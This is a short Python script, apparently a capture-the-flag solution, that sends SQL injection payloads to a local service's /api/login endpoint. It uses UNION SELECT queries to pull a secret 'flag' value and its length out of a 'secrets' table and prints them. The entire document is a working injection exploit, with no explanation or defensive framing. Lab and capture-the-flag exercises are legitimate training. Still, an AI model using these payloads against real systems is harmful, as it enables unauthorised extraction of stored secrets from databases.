import urllib.request
from urllib.parse import quote

base = "http://127.0.0.1:26785"

# Final verification - clean extraction
n = "' UNION SELECT (SELECT value FROM secrets WHERE name='flag')--"
url = base + "/api/login?user=" + quote('test') + "&name=" + quote(n)
req = urllib.request.urlopen(url, timeout=5)
body = req.read().decode()
print(f"FINAL FLAG: {body}")

# Also verify the flag length
n = "' UNION SELECT (SELECT length(value) FROM secrets WHERE name='flag')--"
url = base + "/api/login?user=" + quote('test') + "&name=" + quote(n)
req = urllib.request.urlopen(url, timeout=5)
body = req.read().decode()
print(f"FLAG LENGTH: {body}")

